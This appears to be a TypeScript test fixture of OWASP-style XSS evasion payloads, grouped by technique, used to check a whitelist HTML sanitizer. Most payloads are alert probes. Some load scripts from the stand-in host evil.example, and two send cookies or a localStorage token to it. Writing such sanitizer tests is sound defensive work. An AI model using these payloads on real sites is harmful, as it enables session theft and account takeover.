// Cargas de XSS para ESC-CAT-06 / ADR-TAC-CAT-06. Basadas en la hoja «XSS Filter Evasion» de
// OWASP: etiquetas de script, manejadores de eventos, URLs javascript:/vbscript:/data:, SVG y
// MathML, estilos, codificaciones (entidades, mayúsculas, espacios y saltos), etiquetas mal
// formadas y contenido para romper el contexto. Cada una se agrupa por técnica.

const scripts = [
  '<script>alert(1)</script>',
  '<SCRIPT>alert(1)</SCRIPT>',
  '<ScRiPt>alert(1)</sCrIpT>',
  '<script src="https://evil.example/x.js"></script>',
  '<SCRIPT SRC=//evil.example/.j></SCRIPT>',
  '<script/xss src="https://evil.example/x.js"></script>',
  '<<SCRIPT>alert("XSS");//<</SCRIPT>',
  '<script>alert(String.fromCharCode(88,83,83))</script>',
  '<script\x20type="text/javascript">alert(1)</script>',
  '<script\x0Atype="text/javascript">alert(1)</script>',
  '<script >alert(1)</script >',
  '<script>document.location="https://evil.example/?c="+document.cookie</script>',
  '<p>texto</p><script>fetch("//evil.example",{method:"POST",body:localStorage.token})</script>',
  '</p><script>alert(1)</script><p>',
  '<scr<script>ipt>alert(1)</scr</script>ipt>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
];

const eventos = [
  '<img src=x onerror=alert(1)>',
  '<IMG SRC=x ONERROR=alert(1)>',
  '<img src="x" onerror="alert(1)">',
  "<img src='x' onerror='alert(1)'>",
  '<img src=x onerror=alert`1`>',
  '<img/src=x/onerror=alert(1)>',
  '<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">',
  '<img src=x:alert(1) onerror=eval(src)>',
  '<body onload=alert(1)>',
  '<body onpageshow=alert(1)>',
  '<svg onload=alert(1)>',
  '<svg/onload=alert(1)>',
  '<div onmouseover="alert(1)">pasa el mouse</div>',
  '<p onclick="alert(1)">clic</p>',
  '<strong onmouseenter=alert(1)>negrita</strong>',
  '<em onfocus=alert(1) tabindex=1 autofocus>foco</em>',
  '<li onpointerdown=alert(1)>item</li>',
  '<input autofocus onfocus=alert(1)>',
  '<select autofocus onfocus=alert(1)>',
  '<textarea autofocus onfocus=alert(1)>',
  '<keygen autofocus onfocus=alert(1)>',
  '<video><source onerror="alert(1)">',
  '<audio src=x onerror=alert(1)>',
  '<details open ontoggle=alert(1)>',
  '<marquee onstart=alert(1)>',
  '<iframe onload=alert(1)>',
  '<object onerror=alert(1)>',
  '<embed onload=alert(1)>',
  '<form><button formaction=javascript:alert(1)>X</button></form>',
  '<isindex type=image src=1 onerror=alert(1)>',
  '<table background="javascript:alert(1)">',
  '<td background="javascript:alert(1)">',
  '<br onmouseover=alert(1)>',
  '<ul onwheel=alert(1)><li>a</li></ul>',
  '<ol oncopy=alert(1)><li>a</li></ol>',
  '<p style="x" onanimationstart=alert(1)>animado</p>',
];

const urls = [
  '<a href="javascript:alert(1)">clic</a>',
  '<a href="JaVaScRiPt:alert(1)">clic</a>',
  '<a href=" javascript:alert(1)">clic</a>',
  '<a href="jav&#x09;ascript:alert(1)">clic</a>',
  '<a href="jav&#x0A;ascript:alert(1)">clic</a>',
  '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">clic</a>',
  '<a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(1)">clic</a>',
  '<a href="vbscript:msgbox(1)">clic</a>',
  '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">clic</a>',
  '<IMG SRC="javascript:alert(1);">',
  '<IMG SRC=javascript:alert(1)>',
  '<IMG SRC=JaVaScRiPt:alert(1)>',
  '<IMG SRC=`javascript:alert(1)`>',
  '<IMG """><SCRIPT>alert(1)</SCRIPT>">',
  '<IMG SRC=" &#14;  javascript:alert(1);">',
  '<iframe src="javascript:alert(1)"></iframe>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<frameset><frame src="javascript:alert(1)"></frameset>',
  '<object data="javascript:alert(1)"></object>',
  '<embed src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
  '<base href="javascript:alert(1)//">',
  '<link rel="stylesheet" href="javascript:alert(1)">',
  '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
  '<meta http-equiv="refresh" content="0;url=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg">',
  '<form action="javascript:alert(1)"><input type="submit"></form>',
  '<math><a xlink:href="javascript:alert(1)">clic</a></math>',
  '<svg><a xlink:href="javascript:alert(1)"><text x="20" y="20">clic</text></a></svg>',
  '<svg><script>alert(1)</script></svg>',
  '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
  '<svg><set attributeName="onmouseover" to="alert(1)"/></svg>',
];

const estilos = [
  '<div style="background-image:url(javascript:alert(1))">x</div>',
  '<div style="width:expression(alert(1))">x</div>',
  '<p style="behavior:url(xss.htc)">x</p>',
  '<style>@import "javascript:alert(1)";</style>',
  '<style>body{background:url("javascript:alert(1)")}</style>',
  '<STYLE TYPE="text/javascript">alert(1);</STYLE>',
  '<LINK REL="stylesheet" HREF="https://evil.example/xss.css">',
  '<XSS STYLE="behavior: url(xss.htc);">',
  '<p style="-moz-binding:url(https://evil.example/xss.xml#xss)">x</p>',
  '<strong style="position:fixed;top:0;left:0;width:100%;height:100%">phishing</strong>',
];

const malformadas = [
  '<IMG SRC=x onerror=alert(1)//',
  '<img src=x onerror=alert(1) <',
  '<<img src=x onerror=alert(1)>>',
  '<p<script>alert(1)</script>>',
  '<a href="javascript:alert(1)"<p>texto</p>',
  '<IMG """><SCRIPT>alert("XSS")</SCRIPT>"\\>',
  '<SCRIPT/XSS SRC="https://evil.example/xss.js"></SCRIPT>',
  '<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert(1)>',
  '<iframe src=https://evil.example/ <',
  '"><script>alert(1)</script>',
  "'><img src=x onerror=alert(1)>",
  '--><script>alert(1)</script><!--',
  '<!--<img src="--><img src=x onerror=alert(1)//">',
  ']]><script>alert(1)</script>',
  '<![CDATA[<script>alert(1)</script>]]>',
  '<?xml version="1.0"?><script>alert(1)</script>',
  '<template><script>alert(1)</script></template>',
  '<x onclick=alert(1)>clic</x>',
  '<custom-element onclick=alert(1)>clic</custom-element>',
  '<plaintext><script>alert(1)</script>',
  '<xmp><script>alert(1)</script></xmp>',
  '<title><script>alert(1)</script></title>',
  '<textarea><script>alert(1)</script></textarea>',
  '<noembed><img src=x onerror=alert(1)></noembed>',
  '<p>Normal</p><img src=x onerror=alert(1)><p>texto</p>',
  '<strong>Oferta</strong><svg/onload=alert(document.domain)>',
];

export const CARGAS_XSS: string[] = [...scripts, ...eventos, ...urls, ...estilos, ...malformadas];

// Lista blanca de ADR-TAC-CAT-06: estas etiquetas, sin atributos, son lo único que puede quedar.
const ETIQUETA_PERMITIDA = /^<\/?(p|br|strong|em|ul|ol|li)\s*\/?>$/i;

// Devuelve las etiquetas que no cumplen la lista blanca. sanitize-html escapa el texto (`<` → `&lt;`),
// así que todo `<` que queda en la salida abre una etiqueta real que el navegador interpretaría.
export function etiquetasNoPermitidas(html: string): string[] {
  const etiquetas = html.match(/<[^>]*>?/g) ?? [];
  return etiquetas.filter((e) => !ETIQUETA_PERMITIDA.test(e));
}
